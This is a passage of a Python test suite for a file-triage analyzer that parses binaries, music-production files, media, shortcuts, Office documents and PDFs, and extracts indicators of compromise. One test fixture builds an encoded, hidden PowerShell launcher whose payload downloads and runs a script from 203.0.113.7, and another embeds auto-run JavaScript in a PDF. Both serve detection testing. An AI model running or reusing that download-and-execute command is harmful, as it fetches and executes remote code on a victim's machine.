    strings = b"\0libc.so.6\0"
    dynamic = struct.pack("<qQqQ", 1, 1, 0, 0)  # DT_NEEDED and DT_NULL
    names_offset = 64
    strings_offset = names_offset + len(names)
    dynamic_offset = (strings_offset + len(strings) + 7) & ~7
    sections_offset = dynamic_offset + len(dynamic)
    header = b"\x7fELF\x02\x01\x01" + bytes(9)
    header += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, 0, sections_offset, 0, 64, 0, 0, 64, 4, 1)
    sections = bytes(64)
    section = "<IIQQQQIIQQ"
    sections += struct.pack(section, names.index(b".shstrtab"), 3, 0, 0, names_offset, len(names), 0, 0, 1, 0)
    sections += struct.pack(section, names.index(b".dynstr"), 3, 0, 0, strings_offset, len(strings), 0, 0, 1, 0)
    sections += struct.pack(section, names.index(b".dynamic"), 6, 0, 0, dynamic_offset, len(dynamic), 2, 0, 8, 16)
    p = os.path.join(OUT, "shared_libraries.elf")
    with open(p, "wb") as f:
        f.write((header + names + strings).ljust(dynamic_offset, b"\0") + dynamic + sections)

    r, out = run(p, sub="elf_analysis")
    assert r["type"].startswith("ELF 64-bit"), r["type"]
    assert "Shared libraries needed" in r["report"]
    assert "libc.so.6" in r["report"]
    assert os.path.isfile(os.path.join(out, "strings.txt"))


def test_flp_project():
    p = fx("song.flp")
    build_flp(p)
    pr = D.parse_flp(open(p, "rb").read())
    assert pr["tempo"] == 140.0 and pr["version"] == "20.8.4.2576"
    assert [c["name"] for c in pr["channels"]] == ["Kick", "Serum", "Bass Osc"]
    assert pr["comments"].startswith("Long comment")
    r, out = run(p)
    assert r["type"] == "FL Studio project (.flp)"
    rep = r["report"]
    for s in ("20.8.4.2576", "140 BPM", "Night Drive", "Producer X", "Trap", "Kick", "VST: Serum", "3x Osc",
              "Drums", "Melody", "Drum Bus", "Pro-Q 3", "Fruity Limiter", "Kick 01.wav", "Missing samples", "Drop"):
        assert s in rep, s
    assert os.path.isfile(os.path.join(out, "flp_summary.txt"))
    assert json.load(open(os.path.join(out, "flp_summary.json")))["tempo"] == 140.0


def test_flp_legacy_ascii():
    ev = [flp_event(66, 95), flp_event(64, 0), flp_event(192, data=b"OldSnare\0"),
          flp_event(196, data=b"C:\\old\\snare.wav\0")]
    data = b"".join(ev)
    p = fx("legacy.flp")
    with open(p, "wb") as f:
        f.write(b"FLhd" + struct.pack("<IhHH", 6, 0, 1, 96) + b"FLdt" + struct.pack("<I", len(data)) + data)
    r, _ = run(p)
    assert "95 BPM" in r["report"] and "OldSnare" in r["report"] and "snare.wav" in r["report"]


def test_wav_midi_media():
    w = fx("loop.wav")
    build_wav(w)
    r, _ = run(w)
    assert r["type"] == "WAV audio"
    assert "PCM, 2 ch, 44100 Hz, 16-bit" in r["report"] and "0.50 s" in r["report"]
    assert "128.00 BPM" in r["report"]
    m = fx("beat.mid")
    build_midi(m)
    r, _ = run(m)
    assert r["type"] == "MIDI file" and "120.0 BPM" in r["report"] and "Drums" in r["report"], r["report"]
    assert "4/4" in r["report"] and "E minor" in r["report"]
    png = fx("img.png")
    with open(png, "wb") as f:
        f.write(b"\x89PNG\r\n\x1a\n" + struct.pack(">I", 13) + b"IHDR" + struct.pack(">IIBBBBB", 640, 480, 8, 6, 0, 0, 0))
    r, _ = run(png)
    assert r["type"] == "PNG image" and "640×480" in r["report"]


def test_powershell_encoded_command():
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    p = fx("launcher.ps1")
    with open(p, "w") as f:
        f.write(f"# test launcher\npowershell.exe -NoP -W Hidden -EncodedCommand {enc}\n")
    r, out = run(p)
    assert r["type"].startswith("PowerShell"), r["type"]
    rep = r["report"]
    assert "Net.WebClient" in rep and "203.0.113.7" in rep
    assert "EncodedCommand" in rep and "downloads from the internet" in rep
    assert os.path.isfile(os.path.join(out, "decoded_encodedcommand.ps1"))


def test_lnk_and_asar():
    l = fx("shortcut.lnk")
    build_lnk(l)
    r, _ = run(l)
    assert r["type"] == "Windows shortcut (.lnk)", r["type"]
    assert "powershell.exe" in r["report"] and "-nop -w hidden" in r["report"]
    assert "hidden/non-interactive PowerShell" in r["report"]
    a = fx("app.asar")
    build_asar(a)
    r, out = run(a)
    assert r["type"] == "Electron app archive (.asar)", r["type"]
    assert os.path.isfile(os.path.join(out, "extracted", "main.js"))
    assert "beat-app 1.2.3" in r["report"] and "main.js" in r["report"]


def test_office_and_pdf():
    d = fx("macro.docm")
    with zipfile.ZipFile(d, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document/>")
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0")
        z.writestr("docProps/core.xml", "<cp:coreProperties><dc:creator>KaiYou</dc:creator></cp:coreProperties>")
    r, _ = run(d)
    assert r["type"] == "Word document (.docx)" and "YES — vbaProject.bin present" in r["report"]
    pdf = fx("doc.pdf")
    with open(pdf, "wb") as f:
        f.write(b"%PDF-1.7\n1 0 obj<</Type /Catalog /OpenAction 3 0 R>>endobj\n2 0 obj<</Type /Pages /Count 2>>endobj\n"
                b"4 0 obj<</Type /Page>>endobj 5 0 obj<</Type/Page>>endobj 3 0 obj<</S /JavaScript /JS (app.alert(1))>>endobj\n%%EOF")
    r, _ = run(pdf)
    assert r["type"] == "PDF document (v1.7)" and "Pages (estimate): 2" in r["report"]
    assert "/JavaScript" in r["report"] and "/OpenAction" in r["report"]


def test_never_raises_on_garbage():
    rnd = random.Random(7)
    cases = {
        "empty.bin": b"",
        "random.bin": bytes(rnd.getrandbits(8) for _ in range(65536)),
        "trunc_pe.exe": build_pe(os.path.join(OUT, "tmp_pe.exe"), imports={"K.dll": ["A"]})[:300],
        "mz_only.exe": b"MZ" + b"\xff" * 100,
        "bad.zip": b"PK\x03\x04" + b"\x00garbage" * 20,
        "bad.class": b"\xca\xfe\xba\xbe\x00\x00\x00\x34\x00\x05\x09",
        "bad.flp": b"FLhd\x06\x00\x00\x00\x00\x00\x01\x00\x60\x00FLdt\xff\xff\xff\x7f\xc3\xff\xff",
        "bad.pyc": importlib.util.MAGIC_NUMBER + b"\0" * 12 + b"\xff\xfe",
        "bad_elf": b"\x7fELF\x02\x01\x01" + b"\xff" * 60,
        "bad.dex": b"dex\n035\0" + b"\xff" * 120,
        "bad_macho": b"\xcf\xfa\xed\xfe" + b"\xff" * 40,
        "bad.asar": b"\x04\x00\x00\x00\x10\x00\x00\x00\x0c\x00\x00\x00{\"files\":{\"a\":",
        "bad.wav": b"RIFF\xff\xff\xff\xffWAVEfmt \xff\xff\xff\xff",
        "bad.lnk": b"\x4c\x00\x00\x00" + bytes.fromhex("0114020000000000c000000000000046") + b"\xff" * 60,
        "bad.gz": b"\x1f\x8b\x08\x00garbage",
        "utf16.txt": "hello world from kaiyou".encode("utf-16"),
    }
    for name, data in cases.items():
        p = os.path.join(OUT, "garbage_in", name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as f:
            f.write(data)
        r, _ = run(p, sub="garbage_" + name)
        assert r["type"], name
    r = D.analyze(os.path.join(OUT, "does_not_exist.exe"), os.path.join(OUT, "nf"))
    assert r["type"] == "Not found"
    r = D.analyze(FIX, os.path.join(OUT, "dir_analysis"))
    assert r["type"] == "Folder" and len(r["report"]) <= 12000


def test_huge_sparse_file_is_fast():
    p = os.path.join(OUT, "huge_sparse.bin")
    with open(p, "wb") as f:
        f.write(b"MZ")
        f.truncate(300 * 1024 * 1024)
    t = time.time()
    r, _ = run(p, sub="huge")
    dt = time.time() - t
    assert dt < 60, dt
    assert r["type"]
    os.remove(p)


def test_report_truncation_budget():
    c = D._Ctx("/x/y.bin", os.path.join(OUT, "trunc"), deep=False)
    os.makedirs(c.out_dir, exist_ok=True)
    c.type = "Test"
    for i in range(12):
        c.add(f"Section {i}", ("line of text number %d\n" % i) * 400)
    c.add("Tiny", "keep me whole")
    r = c.result()
    assert len(r["report"]) <= 12000
    assert "keep me whole" in r["report"] and "truncated" in r["report"]
    full = open(os.path.join(c.out_dir, "report.md")).read()
    assert len(full) > 50000


def test_capabilities_and_iocs():
    caps = D.capabilities(["VirtualAllocEx", "WriteProcessMemory", "RegSetValueExW", "midiOutOpen", "BCryptEncrypt"])
    assert "registry" in caps and "audio / MIDI" in caps and "crypto" in caps
    assert any(k.startswith("process/injection-ish") for k in caps)
    iocs = D.find_iocs(["see https://a.example.com/x and 192.168.1.20, mail me@example.com",
                        "HKEY_CURRENT_USER\\Software\\Image-Line\\FL Studio", "C:\\Users\\me\\beats\\kick.wav",
                        "version 1.0.0.1"])
    assert iocs["urls"] == ["https://a.example.com/x"]
    assert iocs["ips"] == ["192.168.1.20"]
    assert iocs["emails"] == ["me@example.com"]
    assert iocs["registry"] and iocs["paths"]


if __name__ == "__main__":
    failed = 0
    tests = [(n, f) for n, f in sorted(globals().items()) if n.startswith("test_") and callable(f)]
    for n, f in tests:
        t = time.time()
        try:
            f()
            print(f"PASS {n} ({time.time() - t:.2f}s)")
        except Exception as e:  # noqa
            failed += 1
            import traceback
            traceback.print_exc()
            print(f"FAIL {n}: {e}")
    print(f"\n{len(tests) - failed}/{len(tests)} passed; outputs in {OUT}")
    sys.exit(1 if failed else 0)
